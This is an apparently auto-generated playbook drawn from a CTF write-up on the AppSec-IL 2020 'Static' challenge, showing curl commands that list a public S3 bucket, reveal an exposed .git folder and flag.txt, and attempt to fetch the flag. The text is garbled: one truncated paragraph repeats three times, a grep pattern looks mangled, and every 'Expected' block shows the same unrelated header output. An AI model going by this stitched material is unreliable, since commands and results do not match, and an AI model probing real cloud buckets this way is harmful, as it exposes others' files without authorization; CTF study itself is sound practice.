# Static

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7815B098E508220A`
> Repository: Dvd848/CTFs
> Original path: 2020_AppSec-IL/Static.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_AppSec-IL/Static.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2020 AppSec IL
**Difficulty:** 

## Description

This is only a static bitcoin currency site. What can go wrong?

## Concept

This is only a static bitcoin currency site. What can go wrong?

## Objective

Reproduce the documented solution for Static and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, file, git

## Phases

### exploitation: Solution

The description isn't lying, the attached website is just a static website about bitcoins. Nothing interesting there. However, the challenge category is "cloud", and when we check the site headers we see: x-amz-id-2 and x-amz-request-id are Amazon headers. So, let's append s3.amazonaws.com and see if we get lucky: Looks like a bunch of files, let's try to extract just the names: Now we cat see that there's a flag hiding there. Can it be this easy? Obviously not. The next step is clearly to downl

```bash
root@kali:/media/sf_CTFs/appsec/Static# curl http://static.appsecil.ctf.today.s3.amazonaws.com/

static.appsecil.ctf.today1000false.git/COMMIT_EDITMSG2020-10-13T09:09:56.000Z&quot;709dad26ae74855d5c97dd3d29321ad4&quot;39STANDARD.git/HEAD2020-10-13T09:09:56.000Z&quot;4cf2d64e44205fe628ddd534e1151b58&quot;23STANDARD.git/config2020-10-13T09:09:56.000Z&quot;0ed3016f577589d5c645cb8183ca4680&quot;157STANDARD.git/description2020-10-13T09:09:56.000Z&quot;a0a7c3fff21f2aea3cfa1d0316dd816c&quot;73STANDARD.git/hooks/applypatch-msg.sample2020-10-13T09:09:56.000Z&quot;ce562e08d8098926a3862fc6e7905199&quot;478STANDARD.git/hooks/commit-msg.sample2020-10-13T09:09:56.000Z&quot;579a3c1e12a1e74a98169175fb913012&quot;896STANDARD.git/hooks/fsmonitor-watchman.sample2020-10-13T09:09:56.000Z&quot;ea587b0fae70333bce92257152996e70&quot;4655STANDARD.git/hooks/post-update.sample2020-10-13T09:09:56.000Z&quot;2b7ea5cee3c49ff53d41e00785eb974c&quot;189STANDARD.git/hooks/pre-applypatch.sample2020-10-13T09:09:56.000Z&quot;054f9ffb8bfe04a599751cc757226dda&quot;424STANDARD.git/hooks/pre-commit.sample2020-10-13T09:09:56.000Z&quot;305eadbbcd6f6d2567e033ad12aabbc4&quot;1643STANDARD.git/hooks/pre-merge-commit.sample2020-10-13T09:09:56.000Z&quot;39cb268e2a85d436b9eb6f47614c3cbc&quot;416STANDARD.git/hooks/pre-push.sample2020-10-13T09:09:56.000Z&quot;3c5989301dd4b949dfa1f43738a22819&quot;1348STANDARD.git/hooks/pre-re
```

**Expected:** root@kali:/media/sf_CTFs/appsec/Static# curl -I http://static.appsecil.ctf.today/
HTTP/1.1 200 OK
Date: Mon, 26 Oct 2020 20:49:37 GMT
Content-Type: text/html
Connection: keep-alive
x-amz-id-2: LpLbIofXGbpH19h/0vVulYUBtWpheY6WLJj/B2dgDCoU31gTqOkAxalalnBBdop8oW3/fcazfw4=
x-amz-request-id: AAAE08000EE6407D
Last-Modified: Tue, 13 Oct 2020 08:44:30 GMT
CF-Cache-Status: DYNAMIC
cf-request-id: 06084583170000e60ca18b8000000001
Report-To: {"endpoints":[{"url":"https:\/\/a.nel.cloudflare.com\/report?s=FO9ZoK9uuH0KVaiA0%2BUraPKdZglXwTN94bpd3VyZjKvyDJBvc%2BWbQ7ANJIokazP4rRdMvK2nQ7mzNr23F7vtS1wYqwUqSoE%2FP1j7GHVXt8zSf8N41HBqivr5"}],"group":"cf-nel","max_age":604800}
NEL: {"report_to":"cf-nel","max_age":604800}
Server: cloudflare
CF-RAY: 5e870b7e8945e60c-LHR

### exploitation: Solution (command 2)

The description isn't lying, the attached website is just a static website about bitcoins. Nothing interesting there. However, the challenge category is "cloud", and when we check the site headers we see: x-amz-id-2 and x-amz-request-id are Amazon headers. So, let's append s3.amazonaws.com and see if we get lucky: Looks like a bunch of files, let's try to extract just the names: Now we cat see that there's a flag hiding there. Can it be this easy? Obviously not. The next step is clearly to downl

```bash
root@kali:/media/sf_CTFs/appsec/Static# curl http://static.appsecil.ctf.today.s3.amazonaws.com/ -s | grep -Po '(?)([^)'
.git/COMMIT_EDITMSG
.git/HEAD
.git/config
.git/description
.git/hooks/applypatch-msg.sample
.git/hooks/commit-msg.sample
.git/hooks/fsmonitor-watchman.sample
.git/hooks/post-update.sample
.git/hooks/pre-applypatch.sample
.git/hooks/pre-commit.sample
.git/hooks/pre-merge-commit.sample
.git/hooks/pre-push.sample
.git/hooks/pre-rebase.sample
.git/hooks/pre-receive.sample
.git/hooks/prepare-commit-msg.sample
.git/hooks/update.sample
.git/index
.git/info/exclude
.git/logs/HEAD
.git/logs/refs/heads/master
.git/objects/0a/67975a74480e8613c168821411e0fafa76dcce
.git/objects/0c/ffcb348ff9cec9cd41492a9e5c5a41d86ce96e
.git/objects/17/fb9eb375b41e9a336598e9c6a0c06f5b1f2bee
.git/objects/9a/91362d44499b0960b61e7d54e06bc5430749f3
.git/objects/a9/227a2517566ab157e6f2e88974cdb0e7a138aa
.git/objects/cd/b77fdfde915490147433b6e89717ae291d8ecd
.git/objects/ce/dbb182b85c38205239bb72029ad208cdf28a4c
.git/objects/d3/696d88d8856698a26e76c4d183f59dc2a6a6f9
.git/refs/heads/master
flag.txt
index.html
pricing.css
quotes/
quotes/2020-10-13.json
```

**Expected:** root@kali:/media/sf_CTFs/appsec/Static# curl -I http://static.appsecil.ctf.today/
HTTP/1.1 200 OK
Date: Mon, 26 Oct 2020 20:49:37 GMT
Content-Type: text/html
Connection: keep-alive
x-amz-id-2: LpLbIofXGbpH19h/0vVulYUBtWpheY6WLJj/B2dgDCoU31gTqOkAxalalnBBdop8oW3/fcazfw4=
x-amz-request-id: AAAE08000EE6407D
Last-Modified: Tue, 13 Oct 2020 08:44:30 GMT
CF-Cache-Status: DYNAMIC
cf-request-id: 06084583170000e60ca18b8000000001
Report-To: {"endpoints":[{"url":"https:\/\/a.nel.cloudflare.com\/report?s=FO9ZoK9uuH0KVaiA0%2BUraPKdZglXwTN94bpd3VyZjKvyDJBvc%2BWbQ7ANJIokazP4rRdMvK2nQ7mzNr23F7vtS1wYqwUqSoE%2FP1j7GHVXt8zSf8N41HBqivr5"}],"group":"cf-nel","max_age":604800}
NEL: {"report_to":"cf-nel","max_age":604800}
Server: cloudflare
CF-RAY: 5e870b7e8945e60c-LHR

### exploitation: Solution (command 3)

The description isn't lying, the attached website is just a static website about bitcoins. Nothing interesting there. However, the challenge category is "cloud", and when we check the site headers we see: x-amz-id-2 and x-amz-request-id are Amazon headers. So, let's append s3.amazonaws.com and see if we get lucky: Looks like a bunch of files, let's try to extract just the names: Now we cat see that there's a flag hiding there. Can it be this easy? Obviously not. The next step is clearly to downl

```bash
root@kali:/media/sf_CTFs/appsec/Static# curl http://static.appsecil.ctf.today.s3.amazonaws.com/flag.txt

AccessDeniedAccess DeniedB4E3B7A68A324EBAX5i0addaCOMzVgekAelnk/rFWoRfvyHeugk4053Wpt6eT0WrgZL7sjy1Sns9u53wpu2jMW9c3g8=
```

**Expected:** root@kali:/media/sf_CTFs/appsec/Static# curl -I http://static.appsecil.ctf.today/
HTTP/1.1 200 OK
Date: Mon, 26 Oct 2020 20:49:37 GMT
Content-Type: text/html
Connection: keep-alive
x-amz-id-2: LpLbIofXGbpH19h/0vVulYUBtWpheY6WLJj/B2dgDCoU31gTqOkAxalalnBBdop8oW3/fcazfw4=
x-amz-request-id: AAAE08000EE6407D
Last-Modified: Tue, 13 Oct 2020 08:44:30 GMT
CF-Cache-Status: DYNAMIC
cf-request-id: 06084583170000e60ca18b8000000001
Report-To: {"endpoints":[{"url":"https:\/\/a.nel.cloudflare.com\/report?s=FO9ZoK9uuH0KVaiA0%2BUraPKdZglXwTN94bpd3VyZjKvyDJBvc%2BWbQ7ANJIokazP4rRdMvK2nQ7mzNr23F7vtS1wYqwUqSoE%2FP1j7GHVXt8zSf8N41HBqivr5"}],"group":"cf-nel","max_age":604800}
NEL: {"report_to":"cf-nel","max_age":604800}
Server: cloudflare
CF-RAY: 5e870b7e8945e60c-LHR

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_AppSec-IL/Static.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_AppSec-IL/Static.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
